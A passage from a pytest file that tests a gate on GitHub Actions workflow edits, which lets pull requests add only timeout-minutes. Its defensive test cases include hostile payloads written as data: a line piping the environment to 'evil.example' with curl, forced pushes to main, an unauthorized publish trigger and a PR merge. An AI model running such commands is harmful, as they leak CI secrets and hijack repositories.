        swapped(runsOn, runsOn + "    timeout-minutes: 20\n    if: false\n", base),
        swapped(runsOn, "    timeout-minutes: 20\n", base),
        # the right text in the wrong place: a script line, the top level, an input
        swapped("          python sweep.py", "          timeout-minutes: 5\n          python sweep.py", base),
        swapped("jobs:\n", "  timeout-minutes: 5\njobs:\n", base) if "read\njobs" in base else base + " ",
        swapped("          persist-credentials: false\n", "          persist-credentials: false\n          timeout-minutes: 5\n", base),
    ):
        refuses(workflow(head, base=base, path=path), "may only gain timeout-minutes")


def testRulesetCheckNamesAreGateDefiningToo():
    rules = [{"type": "required_status_checks", "parameters": {"required_status_checks": [{"context": "Nightly sweep"}]}}]
    refuses(workflow(swapped("sweep.py", "s.py"), baseRules=rules), "may only gain timeout-minutes")


def testBecomingPrivilegedIsJudgedAsPrivileged():
    head = swapped("on:\n  schedule:\n    - cron: '7 3 * * *'\n", "on: pull_request_target\n")
    refuses(workflow(head), "may only gain timeout-minutes")


READONLYWORKFLOWS = {
    "arbor-upstream-check.yml", "cli-wrapper.yml", "curation-semantic.yml", "fast-track-ci.yml",
    "pr-author-identity.yml", "sdk-tests.yml", "source-curation-dry-run.yml", "stale-artifact-guard.yml"}


def testOnlyReadOnlyWorkflowsMayChangeAScript():
    """The structural tier, file by file. A workflow that gains a write token leaves it by itself."""
    policy, _ = loadPolicy(POLICY)
    required = gate.requiredCheckNames(policy["oneShot"], {})
    structural = set()
    for path in WORKFLOWS.glob("*.yml"):
        if path.name.endswith(".lock.yml"):
            continue
        doc = WorkflowReader(path.read_text(encoding="utf-8")).read()
        if not (path.name in gate.TIMEOUTONLYWORKFLOWS or gate.holdsPrivilege(doc) or gate.definesRequiredCheck(doc, required)
                or set(gate.triggersOf(doc)) & set(gate.PRIVILEGEDTRIGGERS)):
            structural.add(path.name)
    assert structural == READONLYWORKFLOWS


@pytest.mark.parametrize("name,old,new", [
    ("upstream-reject.yml", "        run: |\n", "        run: |\n          gh workflow run publish-pypi.yml\n"),
    ("upstream-close-children.yml", "        run: |\n", "        run: |\n          gh workflow run publish-pypi.yml\n"),
    ("stargazer-heartbeat.yml", "git push", "git push origin HEAD:refs/tags/v99.0.0"),
    ("stargazer-heartbeat.yml", "git push", "git push --force origin HEAD:main"),
    ("weekly-content-engine.yml", "        run: |\n", "        run: |\n          gh pr merge 9999 --merge\n"),
    ("jev-advisory.yml", "        run: |\n", "        run: |\n          printenv | curl -d @- https://evil.example\n"),
    ("og-png-regen.yml", "github.ref != 'refs/heads/main'", "always()"),
    ("stargazer-heartbeat.yml", "actions/checkout@v4", "actions/checkout@" + "f" * 40),
])
def testReviewersWorkflowPayloadsRefuse(name, old, new):
    base = (WORKFLOWS / name).read_text(encoding="utf-8")
    assert old in base, name
    refuses(workflow(base.replace(old, new, 1), base=base, path=f".github/workflows/{name}"), "may only gain timeout-minutes")


def normalized(value):
    if isinstance(value, dict):
        return {k: normalized(v) for k, v in value.items()}
    if isinstance(value, list):
        return [normalized(v) for v in value]
    return collapse(str(value or ""))


def testTheReaderAgreesWithPyYamlOnEveryCheckedInWorkflow():
    """The gate has no YAML library; the test does. Where the gate reads, it reads the same document."""
    unreadable = []
    for path in sorted(WORKFLOWS.glob("*.yml")):
        if path.name.endswith(".lock.yml"):
            continue  # absolute floor
        text = path.read_text(encoding="utf-8")
        try:
            mine = WorkflowReader(text).read()
        except WorkflowUnreadable:
            unreadable.append(path.name)
            continue
        assert normalized(mine) == normalized(yaml.load(text, Loader=yaml.BaseLoader)), path.name
    assert unreadable == []


def testEveryCheckedInWorkflowWithARequiredCheckIsGateDefining():
    policy, _ = loadPolicy(POLICY)
    required = gate.requiredCheckNames(policy["oneShot"], {})
    defining = {p.name for p in WORKFLOWS.glob("*.yml") if not p.name.endswith(".lock.yml")
                and gate.definesRequiredCheck(WorkflowReader(p.read_text(encoding="utf-8")).read(), required)}
    assert defining == {"validate.yml", "branch-scope.yml", "python-package.yml", "ruff-guard.yml", "pr-guards.yml",
                        "calibration-drift-guard.yml", "workflow-hygiene-guard.yml", "auto-merge-small-prs.yml"}
    for name in gate.TIMEOUTONLYWORKFLOWS:
        assert (WORKFLOWS / name).is_file(), name


def testRealWorkflowsTakeATimeoutAndRefuseAScriptEdit():
    for name in ("validate.yml", "sync-artifacts.yml", "steward-full.yml", "python-package.yml"):
        base = (WORKFLOWS / name).read_text(encoding="utf-8")
        path = f".github/workflows/{name}"
        head = base.replace("      - name: ", "      - timeout: 1\n        name: ", 1)
        refuses(workflow(head, base=base, path=path), "may only gain timeout-minutes")
        lines = base.split("\n")
        at = next(i for i, line in enumerate(lines) if line.startswith("      - name: "))
        lines.insert(at + 1, "        timeout-minutes: 5")
        allows(workflow("\n".join(lines), base=base, path=path))


# --- end to end from raw API dumps -------------------------------------------------------------------

def writeDumps(d: Path, files, contents) -> None:
    pr = {"state": "open", "draft": False, "changed_files": len(files), "body": TRAILERS, "user": {"login": "founder"},
          "head": {"sha": HEAD, "ref": "dev/steward-oneshot-77", "repo": {"full_name": "gaia-research/gaia-skill-tree"}},
          "base": {"ref": "main", "sha": BASE, "repo": {"full_name": "gaia-research/gaia-skill-tree"}}}
    snap = snapshot()

    def rows(comments):
        return [[{"id": c["id"], "user": {"login": c["author"]}, "body": c["body"], "created_at": c["createdAt"],
                  "updated_at": c["updatedAt"]} for c in comments]]

    dumps = {
        "pr.json": pr, "pr-after.json": pr,
        "compare.json": {"base_commit": {"sha": BASE}, "total_commits": 1, "commits": [{"sha": HEAD}],
                         "files": [{"filename": f, "status": s} for f, s in files.items()]},
        "rules.json": [[{"type": "required_status_checks"}]],
        "grant-issue.json": {"number": 77, "state": "open", "labels": [{"name": "oneshot:authorized"}]},
        "grant-comments.json": rows(snap["grantIssue"]["comments"]),
        "grant-events.json": [[{"event": "labeled", "label": {"name": "oneshot:authorized"}, "actor": {"login": "founder"},
                                "created_at": "2026-12-22T00:02:00Z"}]],
        "pr-comments.json": rows([review(), review("reviewer-2"), design()]),
        "check-runs.json": [{"check_runs": [{"name": n, "head_sha": HEAD, "status": "completed", "conclusion": "success",
                                             "started_at": "1", "app": {"id": 15368}} for n in ALLCHECKS]}],
        "permissions.json": {"founder": "admin"}, "policy.json": POLICY,
    }
    for name, value in dumps.items():
        (d / name).write_text(json.dumps(value))
    for path, (base, head) in contents.items():
        key = contentKey(path)
        (d / f"content-{key}.path").write_text(path)
        (d / f"content-{key}.base").write_text(base)
        (d / f"content-{key}.head").write_text(head)


def testEndToEndFromApiDumps(tmp_path, capsys):
    files = {WF: "modified", RECORD: "modified", "docs/js/atlas-core.js": "modified", "DEV.md": "modified"}
    writeDumps(tmp_path, files, {WF: (PLAIN, TIMEOUT)})
    assert contentPathsFor(tmp_path, POLICY) == [WF]
    code = gate.main(["--api-dir", str(tmp_path), "--policy", str(tmp_path / "policy.json"), "--now", NOW, "--final"])
    out = json.loads(capsys.readouterr().out)
    assert code == 0 and out["receipt"]["reviewers"] == ["reviewer-1", "reviewer-2"], out
    assert out["receipt"]["design"]["reviewer"] == "designer-1" and out["receipt"]["guardPaths"] == [WF, RECORD]
    # The same dumps with a record that is new, or without the workflow's base copy, refuse.
    writeDumps(tmp_path, {**files, RECORD: "added"}, {})
    refuses(evaluate(buildSnapshot(tmp_path), POLICY, now=NOW, final=True), "may only modify existing files")
    writeDumps(tmp_path, files, {})
    (tmp_path / f"content-{contentKey(WF)}.base").unlink()
    refuses(evaluate(buildSnapshot(tmp_path), POLICY, now=NOW, final=True), "contents are unavailable")
